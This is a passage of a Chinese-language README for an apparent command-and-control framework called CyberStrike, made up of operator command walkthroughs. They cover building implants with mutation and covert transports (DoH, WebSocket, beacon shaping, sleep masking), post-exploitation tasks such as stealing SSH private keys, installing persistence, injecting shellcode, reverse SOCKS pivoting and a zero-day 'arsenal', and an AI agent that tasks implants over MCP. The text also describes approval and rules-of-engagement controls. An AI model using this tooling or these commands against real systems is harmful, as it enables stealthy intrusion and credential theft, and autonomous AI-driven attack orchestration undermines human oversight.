./bin/c2ctl pki issue-role --role ai --name recon --out-prefix ./ai-recon
./bin/c2ctl pki cold-root --out operator-signing-key.pem --pub-out operator-signing-pub.pem
# teamserver 启动时加 --shred-pubkey ./operator-signing-pub.pem
./bin/c2ctl key shred --confirm --confirm-phrase SHRED-ENVELOPE \
  --hardware-key operator-signing-key.pem  # 不可逆：双确认 + 硬件密钥断言
```

### 控制面 mTLS 登录

先用保留的 token 管理端口签发短效操作员证书，再用独立的凭据文件走 mTLS：

```bash
./bin/c2ctl pki issue-role --role operator --name alice --out-prefix ./alice
export CYBERSTRIKE_CREDENTIALS=./creds-alice.json
./bin/c2ctl login --server 127.0.0.1:7445 \
  --cert ./alice.crt --key ./alice.key --ca ./alice-ca.crt --name alice
./bin/c2ctl listener list
./bin/c2ctl pki issue-role --role builder --name factory --out-prefix ./factory
./bin/c2ctl pki revoke <serial>      # 下一次 RPC 立即 PermissionDenied，活动流同步取消
unset CYBERSTRIKE_CREDENTIALS
```

角色权限：`operator` 可调用全部 `ControlService`；`ai` 可读会话/事件/能力并
`CreateTask`，但不能创建 Listener/修改边缘或 Profile/吊销或焚毁；`builder`
仅允许构建相关的最小 RPC（`GetServerInfo`/`ListListeners`/`EnrollImplant`/
`GetEdgeBundle`/`RecordPayload`/`ListPayloads`/`Keepalive`）；`analyzer` 仅允许
`GetServerInfo`/`GetArtifact`/`ListEvents`/`WatchEvents`/`ApplyGraphDiff`/
`Keepalive`。`--admin-mtls-addr -` 可关闭 mTLS 监听，
`--admin-mtls-host <dns>`（可重复）追加服务端证书 SAN。完成首轮证书签发后，
可用 `--admin-addr -` 重启 Teamserver 进入严格 mTLS 模式：legacy token gRPC
不再监听，token 鉴权与 Web `Login` 全部拒绝（`--admin-addr` 与
`--admin-mtls-addr` 不能同时为 `-`）。

严格 mTLS 模式下浏览器操作台使用独立的 `--web-mtls-addr` 监听（控制面 CA
签发服务端证书并强制客户端证书，`--web-mtls-host <dns>` 可追加 SAN）：

```bash
./bin/teamserver --data-dir ./var/teamserver --admin-addr - \
  --admin-mtls-addr 127.0.0.1:7445 --web-addr - \
  --web-mtls-addr 127.0.0.1:7447 --implant-addr 127.0.0.1:8080 ...
# 浏览器信任控制面 CA 并出示 pki issue-role 签发的 operator 证书后打开
# https://127.0.0.1:7447/ui/ ；页面经 /api/web/session 识别证书身份后免 token 登录。
# 非 operator 证书沿用与 gRPC 相同的最小权限矩阵，/api/web/* 仅 operator 可用；
# 吊销后下一次请求即 401，已订阅的 SSE 事件流同步断开。
```

边缘 `ListenAddr` 是纯 `host:port`，载荷的 `--edge-url` 使用 `https://`（边缘
节点默认生成内存内一次性自签外层证书；植入体不固定外层证书，真实认证由
L2 Noise_IK 完成，以兼容企业 SSL 审查代理）。WebSocket 载体使用同一结构化
Profile，令牌放在 Query 中（`gate.token_in=query`），边默认监听 HTTP/1.1 与
HTTP/2（ALPN `h2`）。`--deadman-timeout 30m` 启用可逆冷锁；`key shred` 需要
`--confirm`、`--confirm-phrase SHRED-ENVELOPE`、离线 `--hardware-key` 断言，且
Teamserver 启动时通过 `--shred-pubkey` 固定公钥。

端到端自动化见 `tests/e2e`（`make e2e` / `go test ./tests/e2e -run M3 -v`）。

## M4 治理闭环快速验证

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --policy-file ./policies/example-policy.yaml \
  --reconcile-interval 1s --session-offline-grace 5s --session-lost-grace 10m &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 能力清单 lint / 发布（三条硬门禁）
./bin/c2ctl capability lint --file capabilities/example-manifest.yaml
./bin/c2ctl capability publish --file capabilities/example-manifest.yaml
./bin/c2ctl capabilities

# 策略查看与干跑
./bin/c2ctl policy list
./bin/c2ctl policy simulate --session <session_id> --capability linux.upload \
  --param path=/tmp/demo --param data_base64=aGk=
./bin/c2ctl policy simulate --session <session_id> --capability linux.upload \
  --param path=/tmp/demo --param data_base64=aGk= --force
./bin/c2ctl policy apply --file ./policies/example-policy.yaml   # 先回归校验再热加载

# 高噪动作 -> HITL 审批；或签发战术包络
./bin/c2ctl run <session_id> linux.upload \
  --param path=/tmp/demo --param data_base64=aGk=
./bin/c2ctl approvals list
./bin/c2ctl approvals approve <task_id> --reason reviewed
./bin/c2ctl envelope create --vrf vrf-lab --capability linux.upload \
  --max-noise 3 --risk-budget 100 --ttl 30m --reason wave-1
./bin/c2ctl run <session_id> linux.upload \
  --param path=/tmp/demo2 --param data_base64=aGk= --envelope <envelope_id> --wait

# 租约/栅栏、取消、清理与图谱
./bin/c2ctl lease acquire <session_id> --mode exclusive --ttl 10m
./bin/c2ctl run <session_id> linux.whoami --fencing-token <token> --wait
./bin/c2ctl lease release <session_id> --token <token>
# 共享读租约：不同操作员/Agent 分别 acquire shared，各自拿独立 token
./bin/c2ctl lease acquire <session_id> --mode shared --ttl 10m
./bin/c2ctl lease list                    # HOLDERS 列列出全部共享持有者
./bin/c2ctl run <session_id> linux.whoami --fencing-token <shared_token> --wait
./bin/c2ctl lease renew <session_id> --token <shared_token> --ttl 10m
./bin/c2ctl lease release <session_id> --token <shared_token>
./bin/c2ctl task cancel <task_id> --reason withdraw
./bin/c2ctl cleanup plan
./bin/c2ctl cleanup run --force
./bin/c2ctl graph --vrf vrf-lab
./bin/c2ctl world paths --vrf vrf-lab --max-hops 4 --max-paths 5
./bin/c2ctl world frontier --vrf vrf-lab --limit 25 --max-deception 60
./bin/c2ctl world split <entity_id> --anchor-type hostname --anchor-value host-split \
  --type host --reason misattributed
./bin/c2ctl world merge <source_entity_id> <target_entity_id> --reason duplicate

# 冷端 Ed25519 验签能力清单（teamserver 启动时加 --capability-pubkey <pub.pem>）
./bin/c2ctl pki cold-root --out ./cold_root.pem --pub-out ./cold_root.pub
./bin/c2ctl capability sign --file capabilities/example-manifest.yaml --key ./cold_root.pem
./bin/c2ctl capability publish --file capabilities/example-manifest.yaml \
  --signature-file capabilities/example-manifest.yaml.sig

# P2P 父子会话仅在同一 L3 RELAY/中继链路下建立；PARENT 列显示父会话
./bin/c2ctl sessions ls
./bin/c2ctl sessions cancel-tasks <parent_session> --cascade --reason stop

# 后台默认 15s 扫描；`sessions ls` 出现 SUSPENDED_OFFLINE 时任务不派发，
# 超过 lost grace 后可看 `events` 中 session.lost / lease.reclaimed，并用
# `c2ctl diagnose --session <session_id>` 查看 transport.session_lost 图层。
./bin/c2ctl events --limit 500
./bin/c2ctl diagnose --session <session_id>
```

浏览器打开 `http://127.0.0.1:7446/ui/`，输入 operator token 即可使用操作工作台；
页面通过 `/cyberstrike.v1.ControlService/<Method>` 与 `/api/web/build*` 调用
同一套鉴权接口。纯浏览器上线流程：左侧“载荷”→ 创建监听器（RoE CIDR 必须覆盖
目标上线 IP；URL 的 `host:port` 会立即被绑定，端口被占用会创建失败）→
生成载荷并下载 → 在目标运行下载的载荷 → 工作台会话树出现会话
→ 选中后在 C2 控制台执行 `whoami`、`ls` 等；右侧切到“文件”抽屉可输入目标路径
浏览目录、下载/上传/删除文件（文件分块通过任务引擎执行，上传/删除会要求人工
确认 `--force`）。Web 载荷构建需要在启动 Teamserver 时
让 `--web-build-source` 指向 CyberStrike 源码根目录（默认 `.`）并确保 `go`
可用；目录无效时“载荷锻造工厂”会显示禁用原因，监听器与配置管理仍可使用。
默认 `127.0.0.1` 仅适合本机验证；跨主机上线请填写 Teamserver 可达的 IP/域名并放行
对应端口；`https://` 与 `pipe://` 监听器不由本机动态端口逻辑绑定（分别交给边缘/TLS
终止与命名管道承载）。
页面顶部可随时切换明亮/黑暗主题，选择保存在浏览器本地。工作台支持 URL 深链与快捷键：`?` 打开快捷键帮助，`Ctrl+K` 命令面板，`Ctrl+反引号` 底部多会话控制台停靠，`Ctrl+B` 折叠会话树，`Ctrl+J` 检视抽屉，`Alt+1..9` 切换导航页，`Alt+↑/↓` 切换会话；当前视图、页签、选中会话与检视目标会写入地址栏 hash，刷新或复制链接即可还原现场。底部停靠区（`Ctrl+反引号`）除会话控制台外，还可在标签栏点「任务台账」「事件流」加入全局台账与实时事件流标签（或经命令面板打开）；收起再展开会保留标签，切换标签不会丢失台账筛选与事件流展开状态。会话页顶部是会话标签条：在左侧列表点击会话即打开/激活对应标签（每个会话记住自己的子页签，主机名重复时追加会话 ID 后缀）；点右侧「并排」或会话右键「并排对照」可左右并排查看两个会话，分屏比例持久化在 `cs_layout_v1`，并排目标与子页签写入 hash（`?split=<会话ID>`）可刷新还原；点并排伙伴标签或副栏「切为主视图」互换左右，副栏 × 或「并排」关闭分屏。`--web-addr -` 可关闭 Web 监听，`--web-addr
127.0.0.1:0` 可用于端口探测/测试。高噪能力（noise_tier >= 3）由人类显式
`--force` 或有效包络覆盖；RoE 越界与 `--force` 无关，永远返回 HARD_DENY。

端到端自动化：`go test ./tests/e2e -run M4 -v`。

## M5 构建验证工厂与离线解析快速验证

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
go build -o bin/builder ./cmd/builder
go build -o bin/analyzer ./cmd/analyzer
go build -o bin/analyzer-worker ./cmd/analyzer-worker

./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --admin-addr 127.0.0.1:7443 --admin-mtls-addr 127.0.0.1:7445 \
  --implant-addr 127.0.0.1:7444 --web-addr 127.0.0.1:7446 &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 工厂与解析器只拿最小权限 mTLS 证书
./bin/c2ctl pki issue-role --role builder --name factory --ttl 1h --out-prefix ./factory
./bin/c2ctl pki issue-role --role analyzer --name parser --ttl 1h --out-prefix ./parser

# 复制并修改 buildspecs/example-build.yaml 的 listener_id 后构建
./bin/builder --server 127.0.0.1:7445 \
  --cert ./factory.crt --key ./factory.key --ca ./factory-ca.crt \
  --spec ./buildspecs/example-build.yaml --out ./payload.bin --go go
./bin/c2ctl payloads

# 轮询 ArtifactCreated 并解析已入库产物（--once 处理完当前事件后退出）
./bin/analyzer --server 127.0.0.1:7445 \
  --cert ./parser.crt --key ./parser.key --ca ./parser-ca.crt \
  --data-dir ./var/analyzer --worker ./bin/analyzer-worker \
  --parser-version m5.0 --once
./bin/c2ctl events --limit 500
./bin/c2ctl graph --vrf vrf-lab

# 清理按倒序执行并追加 linux.stat 二次核销；导出报告
./bin/c2ctl cleanup run --force
./bin/c2ctl report --vrf vrf-lab --format md --out ./report.md
```

`mutation.level` 0–3 控制变异档位，`mutation.seed` 固定后同配方产物字节可复现；
不同 seed 的 sha256 与 `mutation_summary` 不同。`lab_fault: crash` 只用于演练
沙箱诊断闭环，正常构建不要填写。Analyzer 对 ZIP/Minidump 等不可信输入强制
运行在无网络、受限 CPU/文件大小/句柄/core=0 的沙箱 worker 中；解析失败与
恶意样本只记录失败诊断，不触发 Graph Diff。`c2ctl report` 的秘密只以指纹形式
出现，不包含明文。

端到端自动化：`go test ./tests/e2e -run M5 -v`。

## M6 AI 编排运行时与 MCP 快速验证

```bash
go build -o bin/agentd ./cmd/agentd

# 签发短效 AI 角色证书（agentd 强制校验 role=ai）
./bin/c2ctl pki issue-role --role ai --name recon-agent --ttl 12h --out-prefix ./ai-recon

# 方式一：MCP over stdio（面向外部 Agent 宿主）
./bin/agentd --server 127.0.0.1:7445 \
  --cert ./ai-recon.crt --key ./ai-recon.key --ca ./ai-recon-ca.crt \
  --data-dir ./var/agentd-mcp --role executor --mcp-stdio

# 方式二：MCP over HTTP + SSE（POST /mcp + GET SSE 通知流）
./bin/agentd --server 127.0.0.1:7445 \
  --cert ./ai-recon.crt --key ./ai-recon.key --ca ./ai-recon-ca.crt \
  --data-dir ./var/agentd-mcp --role recon --mcp-listen 127.0.0.1:7448

# 方式三：agentd 独立编排循环（OpenAI 兼容模型端点配置）
cp models/example-models.yaml ./my-models.yaml   # 修改 endpoint / api_key_env
./bin/agentd --server 127.0.0.1:7445 \
  --cert ./ai-recon.crt --key ./ai-recon.key --ca ./ai-recon-ca.crt \
  --data-dir ./var/agentd-run --role executor --agent-id recon-agent \
  --goal "enumerate the session identity with lowest noise" --vrf vrf-lab \
  --model-config ./my-models.yaml --max-steps 20 --max-tokens 50000 --resume
```

MCP 工具按角色最小权限过滤，能力工具由 Teamserver 能力契约动态生成（仅
`ai_allowed: true`）；`tools/call` 只返回异步 `TaskTicket`，等待通过
`wait_for_events` 与检查点停车实现，不阻塞大模型。所有合成标识符
（`H_*`/`U_*`/`SREF_*`/`SESS_*`/`dom*.local`/`198.18.*`）在入站还原时校验，
臆造词元直接返回 `E_UNMAPPED_REDACTION_TOKEN`；目标侧自由文本永远位于随机
边界的 `[[UNTRUSTED_TARGET_DATA_<随机>]]` 污点块中。`--redaction-mode
STRICT_LOCAL` 或 `offline_analyst` 角色只会路由到 `local: true` 的模型端点。
步数/Tokens/费用/无进展循环触发自动挂起并落盘检查点，`--resume` 后继续。
`agentd` 完全可选：不启动它时 M0–M5 全人工流程与测试不受影响。

端到端自动化：`go test ./tests/e2e -run M6 -v`。

## M7 硬化与实战前验收快速验证

```bash
go build -o bin/teamserver ./cmd/teamserver
go build -o bin/c2ctl ./cmd/c2ctl
./bin/c2ctl pki cold-root --out operator-signing-key.pem --pub-out operator-signing-pub.pem
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --passphrase-file ./passphrase.sec --shred-pubkey ./operator-signing-pub.pem &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 单张诊断视图（TraceID / task / session）
./bin/c2ctl diagnose --trace <trace_id>
./bin/c2ctl diagnose --task <task_id> --format json
./bin/c2ctl diagnose --session <session_id>

# 五级失陷 Runbook
./bin/c2ctl incident list
./bin/c2ctl incident show teamserver
./bin/c2ctl incident run implant --implant <implant_uuid>
./bin/c2ctl incident run edge --edge <edge_id>
./bin/c2ctl incident run ai --serial <ai_cert_serial> --agent <agent_actor_id>
./bin/c2ctl incident run operator --serial <operator_cert_serial>
# 默认可逆冷锁：保留 key_envelope.sealed，重启输入口令恢复
./bin/c2ctl incident run teamserver --mode freeze
# 仅明确决定永久放弃时：双确认 + 硬件密钥断言，不可逆密码学焚毁
./bin/c2ctl incident run teamserver --mode shred \
  --confirm --confirm-phrase SHRED-ENVELOPE --hardware-key ./operator-signing-key.pem

# 供应链、零出网与密钥卫生回归
./scripts/supply-chain-check.sh
```

完整处置步骤见 `Docs/M7失陷处置Runbook.md`，启用前逐项核对见
`Docs/M7授权项目启用检查单.md`。`FreezeServer`/`GetDiagnostics`/`ShredEnvelope`
均只对 operator 角色开放，AI/MCP 工具集永不暴露。

端到端自动化：`go test ./tests/e2e -run M7 -v`。

## M9 传输隐蔽快速验证

```bash
# 在 M1 手动步骤的 teamserver / listener / session 就绪后：缩短对账与重协商阈值便于观察
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken \
  --reconcile-interval 500ms --session-offline-grace 1s --session-lost-grace 2s \
  --transport-rekey-age 4s --transport-rekey-bytes 67108864 &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 心跳覆盖与工作窗口（IANA 时区缺省 UTC；--clear 恢复编译期配置）
./bin/c2ctl sessions heartbeat <session_id> --sleep 30 --jitter 20 \
  --work-window 'Mon-Fri 09:00-19:00 Asia/Shanghai'
./bin/c2ctl sessions heartbeat <session_id> --sleep 60 --jitter 10 \
  --work-window '* 00:00-24:00 UTC'
./bin/c2ctl sessions heartbeat <session_id> --clear
./bin/c2ctl sessions ls      # 末尾 EPOCH / WINDOW 两列，SLEEP 为生效值

# 植入体侧重协商阈值（写入配置；0/省略 = 默认 21600s / 64 MiB）
./bin/c2ctl implant enroll --listener <listener_id> --out implant.json \
  --rekey-after-sec 3600 --rekey-after-bytes 33554432
./bin/c2ctl build --sleep 5 --rekey-after-sec 3600 --rekey-after-bytes 33554432

# 观察 workhorse 日志 "heartbeat policy applied" / "server requested transport rekey" /
# "transport rekeyed"；sessions ls 的 EPOCH 随重协商递增且会话 ID 不变。

# WebSocket 直连载体（同一 HTTP 端口 /v1/ws；wss:// 同理）
./bin/c2ctl implant enroll --listener <listener_id> --out ws.json \
  --server-url ws://127.0.0.1:8080 --sleep 1 --jitter 10
./bin/workhorse -config ws.json   # 上线后 sessions ls 仍有 EPOCH，whoami 可用

# TCP / DoH 载体（teamserver 需带 --implant-tcp-addr 127.0.0.1:7447）
./bin/c2ctl implant enroll --listener <listener_id> --out tcp.json \
  --server-url tcp://127.0.0.1:7447 --sleep 1 --jitter 10
./bin/c2ctl implant enroll --listener <listener_id> --out doh.json \
  --server-url doh+http://127.0.0.1:8080 --sleep 1 --jitter 10

# 信标级塑形（先发布监听器活跃 L1 Profile；--beacon-shaping 读取最新 active 版本）
./bin/c2ctl profile publish --listener <listener_id> --id direct-sync --version 1 --file profile.json
./bin/c2ctl build --beacon-shaping --server-url http://127.0.0.1:8080
# 边缘 WebSocket 载体
./bin/c2ctl build --edge-url https://<edge> --edge-transport ws

# 长尾心跳（百分比 0–400，密钥取模后的 u^3 长尾）
./bin/c2ctl sessions heartbeat <session_id> --sleep 30 --jitter 20 --long-tail 150

# OOB 自动交接：默认 >1 MiB 任务结果转 OOB；可调阈值/强制监听器偏好
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken --oob-handoff-bytes 300000
./bin/c2ctl listener create --name l1 --bind 127.0.0.1:8080 --prefer-oob
# Workhorse 日志出现 "blob oob handoff offered"；blob_transfers.state=COMMITTED

# 新能力（port_check 需先有本机监听端口）
./bin/c2ctl run <session_id> linux.port_check --params-json '{"target":"127.0.0.1:22","timeout_ms":1000}' --wait
./bin/c2ctl run <session_id> linux.cron --wait
./bin/c2ctl run <session_id> linux.cred_enum --wait

# M8-4 高噪声能力（默认策略进入 PENDING_APPROVAL；审批后执行；清理核对 footprint）
./bin/c2ctl run <session_id> linux.token_enum
./bin/c2ctl run <session_id> linux.cred_collect --params-json '{"path":"/home/op/.ssh/id_rsa","max_bytes":4096}'
./bin/c2ctl run <session_id> linux.persist_install --params-json '{"mechanism":"file","name":"demo","path":"/tmp/cs-persist","command":"echo persisted"}'
./bin/c2ctl approvals approve <task_id> --reason "reviewed"
./bin/c2ctl cleanup plan --session <session_id>   # 显示 linux.persist_remove 待清理 footprint
./bin/c2ctl run <session_id> linux.persist_remove --params-json '{"name":"demo","path":"/tmp/cs-persist"}'
./bin/c2ctl approvals approve <task_id> --reason "cleanup approved"
# Windows 另可用 mechanism=run_key（path=HKCU\Software\...）与 linux.inject（pid+shellcode_base64）

# Web 登录后（token 取自 Login 响应 accessToken）：
#   GET  /api/web/playbook            -> 内置 recon-5 / persist-cred-audit / port-probe
#   POST /api/web/playbook            -> {"playbookId":"recon-5","sessionId":"<sid>"}
#   GET  /api/web/data-plane          -> OOB offer / Blob 传输 / Pivot 流快照
#   POST /api/web/oob/offers          -> {"chunk_count":2,"ttl_seconds":120}
#   POST /api/web/oob/burn            -> {"transfer_id":"<id>"}
#   POST /api/web/preflight           -> 真实临时构建的投递前预检计分卡

# Windows 睡眠保护/睡眠混淆单测（本机）
go test ./implant/workhorse -run 'TestSleepMask|TestProtectSensitiveBytes' -count=1 -v
go test ./implant/workhorse -run 'TestPostTCPCarrier|TestPostDoHCarrier|TestPostBeacon' -count=1 -v

go test ./tests/e2e -run 'M9|M10' -v   # Linux 验收环境（M9 含 WS/TCP/DoH/边缘 WS/塑形/长尾/OOB，M10 含 Playbook/能力/数据面/OOB）
```

窗口外植入体一次休眠到下一个开窗时刻；服务端对账、任务期限与超时探测按有效心跳与
窗口内活跃时长计算，因此窗口外不会误判离线或误转人工核查。

## M10 治理化 Playbook、凭据金库与 AI 运行态快速验证

```bash
# Playbook 列表/自定义/执行/运行账本（内置不可改；模板仅允许 params / steps 上游字段）
./bin/c2ctl playbook list
cat > /tmp/custom-read.json <<'JSON'
{"id":"custom-read","name":"读取指定文件","errorPolicy":"stop_on_error",
 "nodes":[{"id":"read","capabilityId":"linux.cat","params":{"path":"{{params.target_path}}"},"requiresParams":["target_path"]}]}
JSON
./bin/c2ctl playbook put --file /tmp/custom-read.json
./bin/c2ctl playbook get custom-read
./bin/c2ctl playbook run custom-read --session <session_id> --param read.target_path=/etc/hosts
./bin/c2ctl playbook runs --playbook custom-read
./bin/c2ctl playbook delete custom-read
./bin/c2ctl playbook run recon-5 --session <session_id> --wait-dependencies

# MCP Playbook 建议（recon/executor 角色；逐步仍走策略/审批/租约，AI 禁用能力硬拒）
#   list_playbooks / propose_playbook {"playbook_id":"recon-5","session":"SESS_..."}

# Web 凭据金库（需 operator 登录令牌；密文不回显于列表）
#   POST /api/web/vault/credentials  {"name":"db","kind":"password","secret":"..."}
#   POST /api/web/vault/unlock       {"token":"<operator bootstrap token>"}   # mTLS: {"confirm":"UNLOCK"}
#   POST /api/web/vault/credentials/<id>/reveal   Header: X-Vault-Unlock: <unlockToken>
#   POST /api/web/vault/lock
#   GET  /api/web/ai-runtime         # 仅检测到 AI_AGENT 活动时前端显示运行态抽屉

# 原生 C/ASM 模板 + YARA + 行为评分卡（需 x86_64-w64-mingw32-gcc 或 gcc）
cat > /tmp/native.yaml <<'YAML'
listener_id: "<listener_id>"
source: "."
target: {goos: windows, goarch: amd64}
template: {name: c-stage0}
verification:
  timeout_sec: 10
  behavior:
    expected_markers: ["self-test ok"]
    forbidden_markers: ["panic:"]
    max_duration_ms: 5000
hygiene:
  forbidden_domains: ["forbidden.example.com"]
  yara_rules:
    - name: private_marker
      source: |
        rule private_marker {
          strings:
            $a = { 4D 5A ?? ?? 50 45 }
          condition:
            $a
        }
YAML
./bin/builder --server 127.0.0.1:7445 --token devtoken \
  --spec /tmp/native.yaml --out ./native.exe
# 评分卡应含 build.template / preflight.yara / verification.behavior

# Analyzer AD/云解析（产物经 linux.cred_collect/linux.cat 上传后由 analyzer 处理）
go test ./internal/analyzer -run 'TestParseAD|TestParseCloud' -count=1 -v
go test ./internal/buildfactory -run 'TestYara|TestTemplate|TestBehavior' -count=1 -v
go test ./internal/server -run 'TestM10Playbook|TestWebCredentialVault|TestWebAIRuntime' -count=1 -v
go test ./internal/mcp -run TestMCPPlaybook -count=1 -v

# 武器库 / 私有 0-day 指纹注册与匹配（写入需 admin 角色）
./bin/c2ctl arsenal upsert --kind zeroday --name "Nginx 1.18 私有 N-day" --severity high --project vrf-lab \
  --capabilities linux.whoami,linux.cat --tags nginx,1.18 \
  --match-json '{"entity_types":["ENTITY_TYPE_HOST"],"anchor_type":"hostname","all_contains":["nginx","1.18"]}'
./bin/c2ctl arsenal list --kind zeroday
./bin/c2ctl arsenal match --project vrf-lab --json
./bin/c2ctl arsenal delete <entry_id>
```

```bash
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken &
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken
```
(mTLS 严格模式下以 operator 证书登录后重复上述 CLI；凭据金库解锁提交 `{"confirm":"UNLOCK"}`。)

## PTY 玻璃柜快速验证

```bash
# 需 Linux（openpty）或 Windows 10 1809+（ConPTY）Workhorse 会话；默认高噪声策略拒绝未确认的打开
./bin/c2ctl pty <session_id>                       # 预期 FailedPrecondition：requires explicit human confirmation
./bin/c2ctl pty <session_id> --force               # 人工强制确认（RoE 硬拒绝仍不可覆盖）
./bin/c2ctl pty <session_id> --force --shell powershell.exe   # Windows 可覆盖默认 cmd.exe
# 或 Web 工作台：会话 → 终端页签（xterm.js，离开/关闭自动保存 Asciicast 录像）
# 关闭后终端底部显示 recording_artifact，可回放录像或打开产物台账
```

## 端口转发与反向 SOCKS 快速验证

```bash
# 本地转发：操作员 127.0.0.1:8080 -> 通过会话访问目标内网 10.0.0.5:80
./bin/c2ctl portfwd --session <session_id> --listen 127.0.0.1:8080 --target 10.0.0.5:80

# 反向端口转发：植入体网络侧监听 127.0.0.1:9000，回连到操作员本机 127.0.0.1:3000
./bin/c2ctl portfwd --session <session_id> --reverse --bind 127.0.0.1:9000 --local 127.0.0.1:3000

# 反向 SOCKS5：在植入体网络侧暴露 SOCKS5 监听（操作员经同一会话路由 CONNECT 目标）
./bin/c2ctl portfwd --session <session_id> --reverse --bind 127.0.0.1:1080 --socks

# 本地 SOCKS5（沿用既有行为）
./bin/c2ctl socks --session <session_id> --listen 127.0.0.1:1080

# 自动检查
go test ./internal/pivot ./internal/server -run 'TestReverse|TestTunnelReverse' -count=1 -v
go test ./implant/workhorse -run 'TestOpenPTYConnWindowsConPTY|TestImplantReverseListenerAcceptsAndRelays' -count=1 -v
```

## M12/P0 后渗透能力包 v3-1 快速验证

```bash
# 能力清单/别名（新能力自动出现在 Web 运行对话框与 MCP 角色裁剪中）
./bin/c2ctl capabilities | grep -E 'process_control|service_enum|registry_|port_scan|screenshot|clipboard|token_impersonate'
./bin/c2ctl run <session_id> linux.service_enum '{}'        # 低噪只读，可直接提交
./bin/c2ctl run <session_id> linux.port_scan '{"cidr":"127.0.0.1","ports":"80,443,8000-8010"}'
./bin/c2ctl run <session_id> linux.process_control '{"action":"suspend","pid":1234}'
./bin/c2ctl run <session_id> linux.registry_write '{"hive":"HKCU","path":"Software\\CyberStrike","name":"Run","value":"cmd.exe","value_type":"string"}'
# 上述 L3 能力默认进入 PENDING_APPROVAL；批准后执行；registry_write 执行成功自动登记 PENDING_CLEANUP 足迹
#   （cleanup_capability_id=linux.registry_delete），清理执行并核销后 footprint 变为 VERIFIED_CLEANED。
go test ./internal/task -run TestM12CapabilityPackV3GovernanceAndRegistryCleanup -count=1 -v
go test ./internal/worldmodel -run TestProjectV3PostExCapabilities -count=1 -v
go test ./implant/workhorse -run TestCapsV3 -count=1 -v
```

## M12/P0 模块仓库、出站代理与 BOF-PE 快速验证

```bash
# 出站代理：构建/登记时嵌入 HTTP CONNECT 或 SOCKS5 代理（凭据仅在 userinfo，不落日志/spec）
./bin/c2ctl build --listener <listener_id> --out proxy-payload.exe --proxy http://user:pass@proxy.local:8080
./bin/c2ctl implant enroll --listener <listener_id> --out implant.json --proxy socks5h://127.0.0.1:1080

# 模块签名/校验/发布/列表/删除（--key 为离线冷端 Ed25519 私钥 PEM；--pubkey 为服务端校验公钥）
./bin/c2ctl module sign --artifact module.dll --manifest module.json --key cold-root.pem --out module.dll.sig
./bin/c2ctl module verify --artifact module.dll --manifest module.json --signature module.dll.sig --pubkey cold-root.pub.pem
./bin/c2ctl module publish --name bof-pe-demo --artifact module.dll --manifest module.json --key cold-root.pem --vrf vrf-lab
./bin/c2ctl module list
./bin/c2ctl module delete <package_id>

# BOF-PE 能力（human-only L3，默认需审批；ExtraDLLImports 策略规则 opsec.dll_imports.review）
./bin/c2ctl policy list | grep dll_imports
./bin/c2ctl run <session_id> linux.bof_pe '{"path":"C:\\temp\\module.dll","args":"hello"}'

go test ./internal/bofpe ./internal/module ./internal/plugin ./internal/provision -count=1 -v
go test ./internal/server -run TestModulePackage -count=1 -v
go test ./internal/policy -run TestExtraDLLImports -count=1 -v
go test ./internal/task -run TestBOFPECapabilityExtraDLLGovernance -count=1 -v
go test ./implant/workhorse -run 'TestTransportDriverSelection|TestHTTPConnectProxy|TestSOCKS5Proxy|TestImplantClientCarrierUsesProxy|TestCapsBOFPE' -count=1 -v
go test ./internal/beacon -count=1 -v
```

## P1/M13 Playbook 控制流（条件分支/延迟/失败边）快速验证

```bash
# 1) 自定义控制流定义：task -> delay -> condition -> true/false 分支
cat > flow.json <<'EOF'
{
  "id": "control-flow-demo",
  "name": "控制流示例",
  "errorPolicy": "continue_on_error",
  "nodes": [
    {"id": "whoami", "capabilityId": "linux.whoami"},
    {"id": "pause", "kind": "delay", "delayMs": 100},
    {"id": "check", "kind": "condition", "condition": "params.mode == \"full\"", "requiresParams": ["mode"], "params": {"mode": "full"}},
    {"id": "full", "capabilityId": "linux.hostname"},
    {"id": "quick", "capabilityId": "linux.sysinfo"}
  ],
  "edges": [
    {"from": "whoami", "to": "pause"},
    {"from": "pause", "to": "check"},
    {"from": "check", "to": "full", "when": "true"},
    {"from": "check", "to": "quick", "when": "false"}
  ]
}
EOF
./bin/c2ctl playbook put --file flow.json
./bin/c2ctl playbook get control-flow-demo

# 2) 执行两个分支（条件/延迟节点不提交任务，计入 completed）
./bin/c2ctl playbook run control-flow-demo --session <session_id> --params-json '{"check":{"mode":"full"}}'
./bin/c2ctl playbook run control-flow-demo --session <session_id> --param check.mode=quick
./bin/c2ctl playbook runs --playbook control-flow-demo

# 3) 基于上游任务终态的分支（如 steps.whoami.state == TASK_STATE_COMMITTED）需加等待：
./bin/c2ctl playbook run control-flow-demo --session <session_id> --wait-dependencies --param check.mode=full

# 条件表达式：&& || ! 短路、== != < <= > >=、括号、params.X、steps.NODE.state|status|task_id；
# 裸词按字符串匹配（COMMITTED、submitted），带空格字符串需加引号；无算术/函数/宿主访问。
go test ./internal/playbook -run 'TestCondition|TestExecuteCondition|TestExecuteFailure|TestExecuteDelay|TestValidateControlFlow|TestRepositoryPersistsControlFlow' -count=1 -v
go test ./internal/server -run TestM10PlaybookControlFlow -count=1 -v
```

## P1/M13 Outbox 事件 Webhook 订阅快速验证

```bash
# 1) 启动 Teamserver（operator-token 经 Login 映射为 bootstrap/admin 角色）
./bin/teamserver --data-dir ./var/teamserver --operator-token devtoken
./bin/c2ctl login --server 127.0.0.1:7443 --token devtoken

# 2) 创建订阅（secret 仅本次输出，请妥善保存）并做同步签名 ping
./bin/c2ctl webhook create --name demo --url http://127.0.0.1:18080/hook --pattern 'task.*' --pattern 'playbook.*'
./bin/c2ctl webhook list
./bin/c2ctl webhook test <subscription_id>

# 3) 生成事件（例如通过 c2ctl/Web 创建任务、运行 Playbook），查看投递与死信并重投
./bin/c2ctl webhook deliveries --subscription <subscription_id> --state delivered
